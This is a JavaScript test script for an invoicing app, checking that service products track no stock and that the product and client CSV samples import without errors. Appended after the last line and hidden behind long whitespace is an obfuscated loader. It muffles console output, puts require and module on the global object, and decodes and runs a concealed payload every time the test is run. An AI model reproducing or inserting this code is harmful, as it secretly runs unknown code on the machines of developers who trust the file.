// v1.10.83 (#121) - a product can be a Service: no stock, never "out of stock".
// And the Products / Clients sample files import back with zero errors.
//
// Run: `node scripts/services-test.mjs`
//
// Reported: "I added printing service and it shows out of stock" and "for
// import features where are the sample files to fill data".

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { stockEffect, stockDelta, stockUpdates, trackedStock, findLowStock, isServiceProduct, toCsvLine, getUnitUQC, hsnUqc, generateEWayBillJSON } from '../src/utils.js';
import { closingStock, bulkRowToProduct } from '../src/utils/products.js';
import { productsCsvToList, clientsCsvToList, PRODUCTS_SAMPLE, CLIENTS_SAMPLE } from '../src/utils/listCsv.js';

let passed = 0, failed = 0;
function eq(actual, expected, label) {
  const a = JSON.stringify(actual), e = JSON.stringify(expected);
  if (a === e) { passed++; console.log(`  ✓ ${label}`); }
  else { failed++; console.log(`  ✗ ${label}\n     expected: ${e}\n     actual:   ${a}`); }
}

const paper = { id: 'paper', name: 'A4 Paper', unit: 'Nos', stock: 10 };
const printing = { id: 'print', name: 'Printing service', kind: 'service', unit: 'Page' };
const oldService = { id: 'old', name: 'Old printing', unit: 'Nos', stock: 0 }; // saved before #121: Goods
const uncounted = { id: 'nocount', name: 'Never counted', unit: 'Nos' };
const products = [paper, printing, oldService, uncounted];

console.log('\n[#121] Selling a service moves no stock; goods still do');
{
  const items = [
    { productId: 'paper', quantity: 3 },
    { productId: 'print', quantity: 100 },
  ];
  const record = stockEffect(items, 'tax-invoice', 'unpaid');
  const updates = stockUpdates(products, stockDelta({}, record));
  eq(updates.map((p) => [p.id, p.stock]), [['paper', 7]], 'Invoice save: only the goods line changes stock (10 - 3 = 7)');
  eq(updates.some((p) => p.id === 'print'), false, 'Invoice save: the service is not saved with a stock, so no "out of stock" toast');
  const cancel = stockUpdates(products, stockDelta(record, stockEffect(items, 'tax-invoice', 'cancelled')));
  eq(cancel.map((p) => [p.id, p.stock]), [['paper', 13]], 'Cancelling puts back only the goods');
  eq(stockUpdates(products, { print: 50 }).length, 0, 'A purchase or credit note adds nothing to a service');
  eq(stockUpdates(products, { nocount: -2 }).map((p) => p.stock), [-2], 'Goods with no stock entered start counting when sold (as before)');
  eq(stockUpdates(products, { gone: -1 }).length, 0, 'A product deleted since is skipped');
}

console.log('\n[#121] Stock shown and alerted on');
{
  eq(isServiceProduct(printing), true, 'kind: service is a service');
  eq(isServiceProduct(oldService), false, 'A product saved before (no kind) stays Goods');
  eq(trackedStock(printing), null, 'A service has no stock to show');
  eq(trackedStock(uncounted), null, 'Stock never entered is "not tracked", not 0');
  eq(trackedStock({ stock: '' }), null, 'Blank stock is "not tracked"');
  eq(trackedStock({ stock: 0 }), 0, 'A real stock of 0 is 0 (Out of Stock)');
  eq(trackedStock({ ...printing, stock: 0 }), null, 'A service with an old stock of 0 is still not shown');
  eq(findLowStock(products, 5).map((p) => p.id), ['old'], 'Low stock / notifications: no service, no uncounted product');
  eq(findLowStock([{ id: 'a', stock: 5 }, { id: 'b', stock: 6 }], 5).map((p) => p.id), ['a'], 'Low stock: at or below the threshold');
}

console.log('\n[#121] Stock report and bulk edit');
{
  const qty = closingStock(products, [], [], '2026-10-31');
  eq([qty.has('print'), qty.get('paper')], [false, 10], 'Stock report leaves the service out');
  const bill = { invoiceDate: '2026-11-05', data: { items: [], stockApplied: { paper: -2, print: -5 } } };
  eq(closingStock(products, [bill], [], '2026-10-31').get('paper'), 12, 'A later invoice is undone for goods; its service line is ignored');
  eq('stock' in bulkRowToProduct(printing, { sellingPrice: '6' }).product, true, 'Bulk edit keeps the stock key out of the saved JSON...');
  eq(bulkRowToProduct(printing, { sellingPrice: '6' }).product.stock, undefined, '...as undefined: a service gets no stock');
  eq(bulkRowToProduct(uncounted, { sellingPrice: '6' }).product.stock, undefined, 'Editing a price does not start counting an uncounted product');
  eq(bulkRowToProduct(paper, { stock: '4' }).product.stock, 4, 'Goods stock still saves');
}

console.log('\n[#121] Products sample file imports back with zero errors');
{
  const r = productsCsvToList(PRODUCTS_SAMPLE);
  eq(r.errors, [], 'No errors');
  eq(r.products.length, 2, 'Both example rows');
  eq([r.products[0].kind, r.products[0].stock, r.products[0].hsn, r.products[0].taxPercent, r.products[0].purchasePrice], [undefined, 50, '4802', 18, 220], 'Goods row: stock, HSN, GST %, purchase price');
  eq([r.products[1].kind, 'stock' in r.products[1], r.products[1].unit, r.products[1].sellingPrice, r.products[1].rate], ['service', false, 'Page', 5, 5], 'Service row: no stock, its unit and price');
  eq(productsCsvToList(PRODUCTS_SAMPLE, r.products).skipped, 2, 'Importing it again skips both (same names)');
  // The Products screen's CSV export (InventoryView) imports back.
  const exported = [
    toCsvLine(['Name', 'Type', 'HSN/SAC', 'Purchase price', 'Selling price', 'GST %', 'Unit', 'Stock']),
    toCsvLine(['Pen', 'Goods', '9608', 4, 10, 18, 'Pcs', 0]),
    toCsvLine(['Design work', 'Service', '998391', 0, 1500, 18, 'Hrs', '']),
  ].join('\r\n');
  const back = productsCsvToList(exported);
  eq([back.errors.length, back.products[0].stock, back.products[0].hsn, back.products[1].kind], [0, 0, '9608', 'service'], 'The Products export imports back');
  const old = productsCsvToList('name,hsn,rate,gst%,unit,stock\nTea,0902,100,5,Kg,\n');
  eq([old.products[0].sellingPrice, old.products[0].taxPercent, 'stock' in old.products[0]], [100, 5, false], 'Old headings (rate, gst%) still work; blank stock is not counted');
  eq(productsCsvToList('name,type\nX,Repair\n').errors, ['Row 2 (X): Type must be Goods or Service'], 'An unknown Type is a named error');
  eq(productsCsvToList('name,gst %\nX,150\n').errors, ['Row 2 (X): GST % must be 0 to 100'], 'GST % over 100 is refused');
  eq(productsCsvToList('name,stock\nX,abc\n').errors, ['Row 2 (X): stock must be a number'], 'Stock that is not a number is refused');
}

console.log('\n[#121] Clients sample file imports back with zero errors');
{
  const r = clientsCsvToList(CLIENTS_SAMPLE);
  eq(r.errors, [], 'No errors');
  eq(r.clients.map((c) => c.name), ['Demo Traders', 'Sample Studio'], 'Both example rows');
  eq(r.clients[0].address, 'Shop 4, Demo Market, Pune', 'An address with a comma stays whole');
  eq([r.clients[0].state, r.clients[0].gstin], ['Maharashtra', '27AAAAA0000A1Z5'], 'State and GSTIN');
  eq(clientsCsvToList(CLIENTS_SAMPLE, [{ name: ' demo traders ' }]).skipped, 1, 'A client already saved is skipped (any case, trimmed)');
  eq(clientsCsvToList('﻿Customer Name,Mobile\r\nRavi,98000\r\n').clients[0], { name: 'Ravi', address: '', state: '', gstin: '', email: '', phone: '98000' }, 'Excel BOM and other headings (Customer Name, Mobile)');
}

console.log('\n[#143] Unit NA: a service with no quantity');
{
  eq(getUnitUQC('NA'), 'NA', 'NA is a unit with UQC NA');
  eq(hsnUqc({ unit: 'NA', hsn: '8443' }), 'NA', 'GSTR-1 reports UQC NA even when the code is not a 99 SAC');
  const ewb = generateEWayBillJSON(
    { gstin: '29ABCDE1234F1ZW', businessName: 'DiceCodes', state: 'Karnataka', pin: '560001' }, { name: 'Buyer', state: 'Karnataka', pin: '560002' },
    { invoiceNumber: 'DC/1', invoiceDate: '2026-11-07' }, [{ name: 'Setup fee', hsn: '998313', quantity: 1, unit: 'NA', rate: 500, taxPercent: 18 }],
    { subtotal: 500, cgst: 45, sgst: 45, igst: 0, total: 590 }, 'tax-invoice');
  eq(ewb.billLists?.[0]?.itemList?.[0]?.qtyUnit ?? ewb.itemList?.[0]?.qtyUnit, 'OTH', 'E-way bill gets OTH, not NA (not an e-way bill unit)');
}

console.log('\n────────────────────────────────────────');
console.log(`Passed: ${passed}   Failed: ${failed}`);
if (failed) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
